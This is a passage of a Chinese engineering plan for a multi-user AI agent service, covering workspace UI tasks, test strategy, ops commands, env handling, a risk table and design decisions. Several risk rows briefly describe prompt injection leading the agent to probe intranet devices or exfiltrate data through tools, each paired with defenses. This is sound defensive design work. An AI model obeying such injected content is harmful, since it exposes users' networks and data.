| T17.7 | 前端地基：`web/src/app/workspace/page.tsx`（顶层独立页、自有头部 chrome、`<Link href="/chat">` 回跳；`Sidebar` 头部行加 Workspace 链接）+ `lib/api.ts` 四包装与 `workspaceFileUrl()`（仿 `attachmentUrl`）+ 纯模块 `lib/wstree.ts` + `useWorkspaceState`（`useCapabilities` 形状）+ `WorkspaceStatusBar` | vitest：`wstree` 纯函数 + `workspaceFileUrl` 编码；`make web-check` 绿；gen-ts 类型被页面消费零 cast。**验证**：见 [progress.md](progress.md) §2 T17.7 | ✅ |
| T17.8 | 文件树面板：懒展开（按目录 fetch+foldPages 合并）、load-more 游标行、loading/empty/failed 三联（Sidebar 家样式）、`?path=` 深链 + 祖先自动展开、每行下载入口、窄屏单栏切换 | vitest：`expandAncestors`/`foldPages`/`mergeExpanded` 合并语义 + `WorkspaceFileTree` 静态标记 6 例；手测深链可落位（留用户）。**验证**：见 [progress.md](progress.md) §2 T17.8 | ✅ |
| T17.9 | 预览面板：`classifyPreview` 分诊——`.md`→既有 `Markdown`（无 rehype-raw）、代码/文本→`CodeBlock`、图片→`<img src=workspaceFileUrl>`、`.html/.svg`/binary/413→下载卡片（HTML 最多以源码文本呈现） | vitest：`classifyPreview` 全矩阵（含 `.svg`→download、超限→download）+ 面板标记分发 9 例。**验证**：见 [progress.md](progress.md) §2 T17.9 | ✅ |
| T17.10 | Reset 对话框：确认模态（文案点名清什么、`attachments/` 保留）、单次发送、结果呈现（`removed_entries`/`container`）、成功后树+状态全量刷新 | vitest：reset 状态机转移表 + 对话框标记 6 例；手测走一遍真页面（留用户）。**验证**：见 [progress.md](progress.md) §2 T17.10 | ✅ |
| T17.11 | 文档收口：architecture.md §7 表把 `/workspaces/current` 单行替换为五端点行（含状态源、413、disposition、reset 保留语义的口径）；plan §9 勾选与本行计数；progress 记录；隐私 grep | `make lint`（含 gen-ts-check）/`make test`/`make web-check` 全绿；（本机有 daemon 则）`make test-docker` 绿；doc 隐私 grep 零命中。**验证**：见 [progress.md](progress.md) §2 T17.11 | ✅ |

### 延后（v1.1+，不在本计划审批范围）

管理控制台（**当前架构下无对应 API，若要做得先推翻 ADR-015**）、后台 bash 任务与 `bash_output`、MCP resources、跨 run 长期记忆、worktree 隔离、OTel/Langfuse 追踪、多节点调度、配置变更的 git-PR 自动化、建议规则片段渲染（原 T7.5，§13-D6 取消），以及任何“用户自助改权限”的产品面（连“替代方案”都不给）。

---

## 10. 测试与质量策略

| 层 | 做法 |
|---|---|
| 配置 | `tests/fixtures/configs/` 下多套目录（valid/冲突/缺 env/引用不存在的工具/world-writable/明文密钥），`make config-check` 与 pytest 双跑；reload 不撕裂快照有专门用例 |
| 模型 | `ScriptedModelClient` 让 loop 完全离线可测；`chat.completions` chunk 录成 fixture（`tests/fixtures/chunks/*.jsonl`）经 **真 SDK 解析路径**（`httpx2.MockTransport`）测归一化；真实调用只走 `live` 标记 + `VANILLA_RUN_LIVE=1`（`make test-live`；默认 `make test` 用 `-m 'not live'` 结构上排除） |
| 沙箱 | 单测用 `FakeSandbox`（断言 argv/env/timeout）；`@pytest.mark.docker` 打真实容器；无 daemon 自动 skip 并在报告里说明 |
| MCP | 官方 SDK 的 in-memory/stdio 示例 server 作 fixture |
| API/e2e | `httpx.AsyncClient(transport=ASGITransport)` + 内存 SSE 解析器，覆盖"发消息→工具→审批→终态→断线重放" |
| 前端 | `vitest`（reducer/store/sse 解帧）+ `tsc --noEmit` strict；Playwright 冒烟视时间在 M13 决定 |
| 静态 | `ruff check` + `ruff format --check` + **`pyright`**（2026-11-22 定案替换 mypy：编辑器与门同源；`[tool.pyright]` standard 起步、向 strict 逐步收紧；include=app+tests 比原 `mypy app` 覆盖面更大。复现性注意：pip `pyright` 是 shim，npm 载荷不在 uv.lock 哈希内，`uv sync` 时需网络一次；Node 本就是 web 侧硬依赖）；`make gen-ts` 漂移即失败；`make config-check` 纳入 lint 目标 |
| 配置值与测试（2026-12-17 定案） | 对出货 `config/` 的用例**只盯合法性，不盯具体值**：可断言"零 findings 装配、索引与目录互为镜像、语法+provenance 齐、无明文密钥、资源引用在界内"；不得钉数值缺省、模型名、工具 enabled 集、示例 slug/规则清单等运维可自由改动的值。需要特定值的功能用例**自带 config 树**（shipped 副本 + YAML 级改写，值归测试所有）或从已装配置快照读回派生值；live 标记用例同理"跑通功能、不钉值"。唯一在册例外：`todo_write` 的禁用位——本 build 无 handler，开它就是虚假能力，属代码事实而非运维选择（同规则另一侧见 `test_config_schema`） |
| 覆盖目标 | `config/`、`agent/`、`permissions/`、`sandbox/`、`workspace/paths.py`、`auth/` ≥ 85%；§3 不变量每条 ≥1 用例（含第 7 条"零配置写入"用 grep 式守卫测试） |
| 回归护栏 | 每个 bug 先加失败用例；本文件验证列写具体命令，避免"看起来能跑" |

---

## 11. 运行形态

```
make dev            # uvicorn app.main:app --reload (:8000) + next dev (:3000)
make test           # pytest -q（docker 用例按可用性 skip）
make config-check   # 配置校验 + 密钥扫描 + 引用完整性（改配置后必跑）
make sandbox-build  # 构建沙箱镜像 vanilla-agent/sandbox:<tag>
make gen-ts         # 事件 DTO → web/src/types/generated
docker compose up   # 生产形态：service + web（config 目录只读挂载）

# 运维 CLI（T3.3；§13-D3：没有 admin 端点，账号面只能从这里改）
uv run python scripts/list_users.py     [--status active|disabled] [--email E] [--limit N] [--json]
uv run python scripts/disable_user.py   (--email E | --user-id ID) [--enable] [--reason TEXT]
uv run python scripts/set_user_quota.py (--email E | --user-id ID) [--max-concurrent-runs N] [--daily-token-budget N] [--reason TEXT]
```
三个脚本共用 `scripts/_ops.py`（path bootstrap、连接、事务、输出）。它们**读部署环境但不需要 provider key**：给了 `--database` 就完全不碰 `load_env()`（应急禁用不该被一把缺失的密钥挡住），没给则按 `DATABASE_PATH` 解析。`list_users.py` 用只读连接打开库；两个写脚本把「改列 + 写 `audit_log`」放进同一个 `BEGIN IMMEDIATE` 事务，所以不存在改动成功而证据缺失的中间态；重复执行同一个 disable 是 no-op 且不再写审计行。

`./data/` 布局：`vanilla.db`（含 WAL）、`artifacts/<sha[0:2]>/<sha>`、`workspaces/<user_id>/`、`backups/`。
**`${env:VAR}` 的展开源只有一个**：`app.core.env.config_environ()` —— 仓库 `.env` 打底、**进程环境覆盖其上**，`app/main.py`（启动与 SIGHUP reload）、`app/config` CLI（`check`/`dump`）与模型测试三处同源。两个刻意的理由：`load_env` 经 pydantic-settings 读 `.env` 只填进 `EnvSettings`，从不写回 `os.environ`，所以 config 层必须显式合并才看得见"只在 `.env` 里"的 key；而优先级必须与 `load_env` 一致，否则 systemd/容器导出的轮换后 key 会被 checkout 里一份陈旧 `.env` 悄悄顶掉。`read_dotenv` 是文件形状读取（`KEY=VALUE`、可选 `export`、剥外层引号），**不支持多行值与转义展开** —— 需要这些语义的部署请把变量放真实环境（systemd unit 正是这么做的，见 T13.6）。

关键 env（部署面）：`OPENAI_API_KEY`、`ALI_KEY`（`config/mcp.yaml` 的联网搜索 server 引用；r3.107 起名单见 `.env.example`）、`SECRET_*`（供配置里 `${env:}` 引用）、`SESSION_COOKIE_SECURE`、`SESSION_TTL_DAYS`、`ALLOW_LOCAL_SANDBOX`、`CONFIG_ALLOW_LOCAL`、`SANDBOX_IMAGE`、`PUBLIC_BASE_URL`、`CONFIG_DIR`/`REPO_ROOT`、`LISTEN_ADDR`（T1.6 新增消费者：config-check 的 §8.11 监听闸门；T13.6 的 systemd unit 须与 uvicorn `--host` 同步导出它）。
**没有 `SECRET_MASTER_KEY`**（r1 里为 per-user secret 表加密而设，配置不入库后不再需要）。
**也没有 `SESSION_SECRET` / cookie signing key** —— ADR-004 的会话是 opaque `token_urlsafe(32)` + DB 存 sha256 的**查表式**校验，不存在需要 HMAC 签名的载荷；T0.2 的 fail-fast 列表里不得出现它（曾经的 r2 初稿写了这条，属于设计自相矛盾，已删）。
**T0.2 已落地**：部署面 env 的读取收口在 `app/core/env.py`（字段白名单由 `tests/unit/test_env.py` 钉死）；上表中的 `PUBLIC_BASE_URL` 待其消费者出现时再加入。仓库根 `.env.example` 模板已提前落地（原属 T13.6 交付项；T0.4 的 hygiene 用例负责钉死"模板可跟踪、真值被忽略"）。

**r3.107（`${env:}` 名单的单作者）**：`.env.example` 的**未注释键集**就是"这个部署面需要哪些名字"的权威名单，测试面**从它派生**，不再各套硬写 dict —— 新 `service/tests/unit/hermetic_env.py::hermetic_environ()`，值按规则给：名字形状像凭据（末段 ∈ {KEY,SECRET,TOKEN,PASSWORD,PASSWD,PASSPHRASE,CREDENTIAL(S),AUTH,CERT}，含无下划线的裸后缀拼法如 `PGPASSWORD`）一律换固定 fake；**空值**换非空占位（空 `${env:}` 是 loader 的**拒绝**，模板笔误不该以无关的 config 错误现身）；其余保留模板原值。派生取代的 4 处硬写副本：`tests/unit/http_app.py`、`test_main_app.py`（5 处）、`test_shipped_config.py`、`test_config_check.py`。配套两条守卫：`test_shipped_config.test_every_shipped_env_reference_has_a_hermetic_value`（用生产函数 `loader.env_references_in` 扫 `config/*.yaml`，引用集必须 ⊆ 派生集——实测：把 `ALI_KEY` 从模板注释掉，该用例指名报错）与 `test_repo_hygiene.test_env_template_values_are_placeholders`（模板值只能是 `<占位符>` 或空，这条是"保留原值"那条规则的安全前提，否则有人填过真值的模板会被读进测试进程）。`.env.example` 头部同时把**两类 env** 分开写清：`env.py` 白名单 vs config `${env:}` 引用的名字（`OPENAI_API_KEY` 两类都是，`ALI_KEY` 只是后者）。**刻意不动**的两处窄环境：`test_config_trust.py`（故意只给一把 key 的信任用例）与 `test_ops_scripts.py`（CLI 的最小环境正是它的论点）。

---

## 12. 风险与缓解

| 风险 | 影响 | 缓解 |
|---|---|---|
| 改配置要 reload/重启，迭代慢 | 运维摩擦、误以为改了没生效 | `kill -HUP <pid>` 即时生效（§7：不再有 HTTP reload 端点，因为无 admin 角色且开放注册）+ `python -m app.config dump` 显示 version/sources sha256 + run 记 `config_version` 可回查当时快照 + 日志打印 reload 结果；`config/README.md` 给"加一个能力要改哪几个文件"清单 |
| `config/` 写权限成为新的提权面（等价于改权限规则） | 一次误配（world-writable、容器可写挂载）= 能力可被篡改 | §8.7：只读挂载 + 属主检查 + world-writable 拒绝启动 + CI `config-check`；T13.7 演练"以 service 身份改配置必须失败" |
| 多环境配置漂移（`*.local.yaml` 不入库） | 线上行为与仓库不一致、难复现 | local 覆盖需显式 `CONFIG_ALLOW_LOCAL=1`；snapshot 记录每个来源的 sha256 并写进 `run.params_json`；report 可 diff |
| 无法 per-user 定制能力，所有用户共享一套（r3 起连 role 都没有） | 多租户场景受限（明确接受） | 写进 §1.2 非目标；将来若要 → 按"分组→多 `ConfigSnapshot`"扩展（配置仍是文件，只是允许 `settings.groups.<name>` 覆盖 enabled 集合），而不是回到 DB 配置或应用内角色 |
| provider key 全局共享 → 花费无法按用户区分账户（**§13-D2 已确认接受**） | 计费/隔离诉求落空；更糟的是"一个用户的花费吃掉所有人的额度" | `usage` 按 user 记 token（归属可查，只是钱出自同一账户）；**`global_hourly_tokens` 账户级熔断 + per-user `daily_token_budget`**双层（§8.10，T13.4 有专门的多用户合计击穿用例）；若将来真需要按用户计费 → 必须重开 per-user 凭据，与 ADR-015 冲突，属重新决策 |
| 装配面在启动期变重（连 MCP、扫 skills/agents、建 hook 总线） | 启动变慢、单个坏 server 拖垮启动 | 连接超时 + 失败降级为 disabled（T11.2）、启动并行化、report 里明确列出失败项 |
| Docker daemon 不可用 → 工具全部失效 | 开发/部署断裂 | `Sandbox` protocol + `FakeSandbox`（测试）与 `LocalSandbox`（dev，显式 env 开启）；启动探测给明确错误 |
| **开放注册 × 一把 key × 每人一个容器**（§13-D3 的直接后果） | 陌生人批量开号 → 账户 token 被吃穿、宿主内存被容器耗尽、沙箱被拿去挖矿/当跳板 | 三道闸门（§8.10/§8.11）：注册 per-IP 限速与每日配额、`global_hourly_tokens` 熔断、`sandbox.max_live_containers` + LRU；`registration.open` 可关，且 `config-check` 在"公网监听 + open=true"时报 error，逼部署者显式确认 |
| **部署环境出网能力差异大**（公共 registry / 默认 PyPI 在部分环境不可达，需要 mirror 或代理） | `docker build`、容器内 `pip install`、`docker pull` 会在"网络明明已放开"的配置下静默失败，排障成本高 | mirror 源与基础镜像 tag 可配置注入（`apt_mirror`/`pip_index_url`/`base_image`，T6.3）+ 构建失败报错需指名失败源。缺省档 `none`（D8）下这条只影响 **build 期**与"显式开网络后"的运行期 |
| **放宽网络后沙箱可达同网段内网设备** | agent 经 prompt injection 可探测/攻击内网设备：路由器管理页、NAS、内网 HTTP 服务；这是"给容器开网络"最被低估的代价 | **缺省档为 `none`（D8）**，该风险仅在部署者显式改 `settings.yaml` + SIGHUP 后成立；bash 保持默认 `ask`；`http_fetch` 是 host 侧工具、不受容器网络模式约束，其门形事实**写进文档不掩饰**（ADR-017：免卡名单≠可达集、地址闸+钉连+`denied_domains` 结构封顶，T6.7/T15）；不在应用层假装做内网过滤——内网 IP 是地址闸的事，**公网地址上的内部服务**是 `denied_domains` 的事 |
| **`none` 默认档的功能代价** | agent 不能 `pip install`/`npm i`/`git clone`；镜像缺的工具就是缺的；用户会看到"莫名其妙装不上依赖"的失败 | 工具链预烘焙进 `sandbox/image/Dockerfile`（T6.3）+ `docs/sandbox.md` 说明"加依赖 = 改 Dockerfile + `make sandbox-build`"；bash/命令失败时把 `ENETUNREACH`/`EAI_AGAIN` 翻译成"沙箱无网络，如需网络请改配置"的可读提示（T6.6）；网络模式是配置项不是运行时协商，切换要留审计 |
| **附件磁盘是开放注册下的新滥用面**（M14/ADR-016：文件是持久的，刷 staged 不烧 token 只吃盘） | 盘满 ⇒ DB、workspace、artifacts 一起出事；比烧配额更便宜的 DoS | 每文件/每消息字节界 + magic-bytes 嗅探（T14.3）+ staged TTL 清理（T14.4）；**部署复核项**：per-user 磁盘预算与 workspace 总量告警（归 T13.4 闸门同族，上线前在 `docs/deploy.md` 勾选） |
| **附件字节可被模型/用户改**（workspace 单一所有者换来的已知语义） | 历史"重放逐字节相同"对图片只到写入请求那一刻为真；文件被改后，旧回合的图片模态内容随之后移（历史回合本就不重挂，落选/降级走文本行） | ADR-016 成文为决策而非缺陷；`attachment.sha256` 记上传时的审计值；若将来要"钉死快照"，改走 artifact 双份存储并另行评审 |
| 事件溯源数据膨胀 | DB 变大、重放变慢 | `visibility=internal` 分离、delta 批量落库（T2.3）、retention 裁剪（T13.5） |
| in-process run 监督与多 worker 冲突 | run 丢失/重复 | v1 强制单进程（启动时检测 `--workers>1` 即拒绝），ADR-014 |
| SSE 断线重放语义错乱 | UI 丢字/重复字 | cursor 全局单调 + 前端按 `(run_id,seq)` 去重 + `Last-Event-ID` 严格重放测试**（T5.1 已落：帧只来自 `event_log`，断线→重连对比全量行、两路 fold 一致均有用例）** |
| 权限"自批"漏洞 | 提权 | 无 `always` 档、run 内不写规则文件、resolve 必须带用户身份、session grant 只在内存 + `audit_log`；**pattern 不可由请求提供**（`PermissionAnswer` 无该字段 + `extra="forbid"`，写入口只有 `POST /interrupts/{iid}/resolve`，且有守卫用例扫 `app/api/**` 与 `app/**` 的 `.grant(` 调用点）（T7.4/T8.2） |
| plan 审批把会话**换档**（比 grant 更宽：它改变此后每一次调用的裁决） | 提权 / 用户被静默切严 | 候选集只来自快照且**只住行**（`PlanPrompt.modes`），答案里的 mode 必须 ∈ 该集合，`bypass`/`plan` 永不入候选；效果只在内存 + 代次键（重启/reload 回落行值，exit 方向变严）；写者唯一（`.set_mode(` 守卫）+ 读侧夹紧（`enforceable`）；痕迹走 `audit_log.thread_mode`（同 `session_grant` 的理由：效果不入库就必须留痕）；免审的 `enter` 只能变严，且 `GET /threads/{id}.effective_permission_mode` 让它对用户可见（单向门必须有出口指示）；运维若对这两个工具写 `ask`/`deny` 规则，`config-check` 报 warning 说明后果（deny 焊死到重启、ask 一次决定两张卡）（T8.4） |
| MCP/插件引入任意代码执行 | 服务权限泄漏 | trust 来自 `plugins.yaml`（需评审）+ command hook 无 shell + 脚本可写性校验 + 资源标签审计（T12.4/T12.5） |
| **mcp SDK 的依赖与导入面较大**（本仓库 37→61 包；client 入口会连带载入整个 `mcp.server` 代码树） | 传递依赖（含 `cryptography`，带原生绑定、历史 CVE 需跟踪）纳入长期审计；进程里存在我们不执行的 server 代码，误用面变大 | 影响可接受，**不设 import 级守卫**（该约束不可执行，见 ADR-007）。口径改为：不实现自己的 MCP server；`cryptography` 不作直接依赖；升级 mcp 前先看 `uv pip tree` 的增量与 `pyjwt[crypto]` 是否仍被 client 拉入 |
| prompt injection 通过抓取内容操纵工具 | 外泄/破坏 | §8.5 包裹标记 + ADR-017 未列站点逐站弹卡（外泄目的地要么先过人的卡、要么进免卡名单）+ SSRF 地址闸与连接钉连 + `denied_domains` + 输出 redact；公网×ask 由 config-check warning 提醒别把审批点成肌肉记忆（T15.3） |
| SQLite 写锁竞争 | 并发 run 下写延迟抖动；等待超过 `busy_timeout=5000ms` 时请求返回 5xx | 单写者 executor + WAL + busy_timeout + delta 批量落库 + per-user 并发上限 |
| **service 容器挂 `/var/run/docker.sock`** | socket == 宿主 root：service 一旦被攻陷即可起特权容器读走全部用户数据与 `vanilla.db`，§8.4 的跨用户隔离失效 | v1 让 service 跑在宿主机（systemd），compose 只装 web；必须容器化时改用受限 socket 代理 / 独立 rootless daemon（§8.4、T13.6） |
| **运行时数据与本地配置被误提交** | `pw_hash`、session token、对话正文、用户 agent 产物一旦进入 git 历史就长期可恢复，撤销成本远高于预防成本 | `.gitignore` 覆盖已落实（T0.1a）+ `git check-ignore` 守卫用例（T0.4）+ `config-check` 扫描未跟踪的 `*.local.yaml` |

---

## 13. 决策与开放问题

### 13.1 已决定（r3，2026-11-20 由用户确认；每条都能追溯到正文改动）

| # | 决定 | 落到哪 |
|---|---|---|
| **D1** | provider 只需 **`base_url` + `api_key` + `model_name` + 通用默认参数**（temperature/max_tokens/top_p/超时/重试/allowed_models）。**不接 Azure OpenAI**（api-version、deployment 路由、AAD token 都不实现） | ADR-001、§5 `settings.yaml`、T4.2 |
| **D2** | **凭据只有一把**（全局 env，`${env:OPENAI_API_KEY}` 引用）。接受"花费无法按用户区分账户" | ADR-001、ADR-015 代价句、§8.10、T13.4 |
| **D3** | **开放注册，且没有 admin 角色**（无邀请码、无首账号特权；`users.role` 取消；配额/禁用走运维 CLI） | ADR-004、ADR-011、§6、§7（无 `/admin/*`；reload→SIGHUP；`/config/report`→CLI；新增 `/capabilities`）、§8.2、§8.11、T1.8、T3.2、T3.3、T3.4、T13.7① |
| **D4** | `session` 授权存活边界**维持现定义**：同一 thread 内、进程重启或 reload（SIGHUP）即失效，不加额外 TTL。**T8.4 把同一条边界给了 thread mode 覆盖**（`ThreadModeStore` 的 key 含快照 `version`，无计时器、无 reload 钩子）：两个内存效果的存活期必须一致，否则「授权还记着但档已回去」或反之都会让一次审批的实际效力无法解释 | ADR-009、§4 `SessionGrantStore`、T7.4 |
| **D5** | **容器网络支持"设置为可访问"**（能力保留）：`settings.sandbox.network_mode` 三档；放宽档下必须每用户一张自定义网络（跨用户不可达与 `internal` 阻断出网都是 T6.4 的验收断言）；出网能力依赖部署环境，故 mirror 源可配置注入（主要影响 build 期） | ADR-005、§8.4、§12 风险行、T6.3、T6.4、T6.7、T13.7③ |
| **D8** | **缺省档 = `none`（最严，连内部 DNS 都不要）** —— 原则：默认状态不应把同网段内网设备纳入 agent 的可达面，开网络必须是显式、可审计的决定。连带三条硬要求：① 镜像必须预烘焙工具链（运行期装不了包）；② `none` 下网络类失败要被翻译成可读提示（T6.6）；③ 必须有一条"全程无网冒烟"，防止功能偷偷依赖网络（T13.7③）。放宽到 `internal`/`per_user_bridge` = 改 `settings.yaml` + `kill -HUP`，即每次开网络都是一次有记录的配置变更 | ADR-005、§5、§8.4、§12 两行、T1.5、T6.3、T6.4、T6.6、T13.7③ |
| **D6** | **配置变更不属于产品，用户侧没有永久档也没有“替代方案”**：授权只有 `once` / `session` / 拒绝三种结局；要永久放开就是**运维动作**（编辑 `config/permissions.yaml` + `kill -HUP`），产品不指向它、也不代劳它（原 T7.5 的“建议片段”取消，同样不做 patch 生成 / PR 自动化）。**受众边界只挡配置身份**：`rule_source` 的 `file:line`/`#index`、配置文件名、schema 与 YAML 形状不进 prompt_json、不进事件、不进模型可读文本（判例同 §7：`/config/report` 移 CLI、`/capabilities` 只给名字）；**规则 `note` 与 `grant_pattern` 是解释通道**，会被用户与模型读到——所以 note 要按对外文案写，内部信息（主机名、事故号）写进 YAML 注释而不是 note。代价成文：用户看不到“是哪一行规则拦的”，运维排查读 DB 列与 CLI 而不是聊天窗口。 | ADR-009、§7、T7.4、T7.6、T8.2、T8.5 |

### 13.2 仍开放（不阻塞 M0，但都带明确的"什么时候必须回答"）

7. **`event_log` 保留期与 thread 导出**（JSON/Markdown）。→ 影响 T13.5；回答时机：retention 实现前。
8. **`cost_usd` 是否需要单价表**（provider 定价随模型变化）；v1 可只报 token。→ 影响 T13.4；回答时机：做 `/usage/summary` 时。
9. **公网部署时注册是否需要额外门禁**（邮箱验证 / 域名 allowlist / 手工审批首账号）。当前只有 per-IP 限速与每日配额（§8.11）——那是"减缓批量开号"，不是"只有真人能注册"。如果这服务会暴露到公网，这一条必须回答；只在受信任内网用可以先不答。→ 影响 T3.3/T3.4。
10. ~~部署环境的内网信任度假设~~ **已由 D8 关闭**：缺省档定为 `none`，放宽需显式改配置 + SIGHUP。衍生事项 —— "哪些工具链必须预烘焙进镜像"变成 `docs/sandbox.md` 里一份要长期维护的清单（T6.3），不再是"agent 自己 pip install 就行"的乐观假设。
11. ~~**`test_api_stream.py` 的 flake**~~ **已由 T6.8 关闭**（三副面孔，各自定位、各自修、各自有回归用例）：
    ① **挂死 = `ProviderClients.aclose` 的活锁**，不是事件中枢的忙等：`while self._closers: await gather(...)`
    的集合成员只由 **done-callback** 摘除，而回调是排度的不是即跑的——当所有 closer 已完成时
    `gather` 走"全部已 done"快路径、**根本不挂起**，于是循环在同一个 ready-callback 里无限重检一个
    没人在这一轮能清空的集合，连 timer 一起饿死（所以 SIGINT 也打不断）。修法是 `settle()` 早就在用的
    批处理形状（取快照 → gather → `difference_update`）；回归用例把"closer 已完成"这个状态直接摆出来，
    并在**独立线程 + 独立事件循环**里跑 `aclose` 后 `join(timeout)`——同一循环里的 `wait_for` 救不了自己
    饿死自己的活锁，这一点值得记住。
    ② **cancel 读回竞态**：`request_cancel` 写完成位并 `task.cancel()` 就返回，终态行由 run 任务自己在
    `except CancelledError` 里稍后写；读走 WAL 只读池、写走单写者执行器，两者之间没有提交边界。
    修法是 `RunManager.cancel` 在确实打断了本进程任务时**有界地**等它落终态
    （`DEFAULT_CANCEL_SETTLE_S`），于是"按了停止的请求不会回答仍在运行"。护栏留在 ini 里而不是重试：
    `faulthandler_timeout`（stdlib 插件，零新依赖，超时会把空转栈打在日志里）。
    ③ 定位期间还抓出**第三副面孔**：run 绑定的流偶发丢收尾帧——`EventHub._items` 里"读到的行 + 没有
    recorder 了"就结束，但终态事件完全可能在这两者之间提交并 signal 本订阅者，于是丢掉**已经耐久**的行。
    修法是先看 `sub.signalled`：唤醒是"还有耐久行没读"的证据，行状态不是。
    → 三条都属唤醒路径，T6.8 接工具确实把它们放大了（每调用多 3–5 帧边界事件），这也是它必须在这
    一片被解决而不是排到后面的原因。
12. ~~**`http_fetch` 的 DNS rebinding 残差**~~ **已由 T15.1 关闭**：地址检查的产出即连接的目标（请求 URL 改写为已验证 IP 字面量，原名走 `Host` 头 + `sni_hostname` 扩展；每跳重定向重新解析、重新钉），"检查一个地址、连接另一个"在构造上不再可能。这也是 ADR-017 `unlisted: ask` 缺省的前置条件，先于 T15.2 落地。

### 13.3 此前轮次已关闭（保留以便追溯编号）

| # | 结论 | 落到哪 |
|---|---|---|
| **D7** | 部署形态：service 跑**宿主机**、`docker-compose.yml` 只装 web、**不挂 `/var/run/docker.sock`**（socket == 宿主 root）。将来若必须容器化 service，需单独评估受限 socket 代理，届时 T6.4 的沙箱交互层要回头适配 | ADR-005、§8.4、T13.6 |
| C1 | 首次提交前的仓库卫生：`.gitignore` 加固 + 下限收紧已落地并进入首个提交（T0.1a ✅）。遗留提醒：**空的 `service/tests/` 不被 git 跟踪**，第一个测试文件落地时才进版本库（T0.4 起自然产生） | §8.6、T0.1a、T0.4 |

---

## 14. 进度日志

> 已迁至 **[docs/progress.md](progress.md)**：计划修订索引（§1）与各 TODO 的实现/验证记录（§2）；已收官里程碑冻结在 **[docs/progress-history.md](progress-history.md)**。
> 维护规则：每完成一个 TODO，在本文 §9 勾选状态并更新头部进度计数，同时在 `progress.md`（只含当前里程碑）追加实现要点与验证记录；本文不再回写验证叙述。新里程碑开启时，`progress.md` 中上一里程碑的整节移入 `progress-history.md`，此后日常进度不再改动存档。
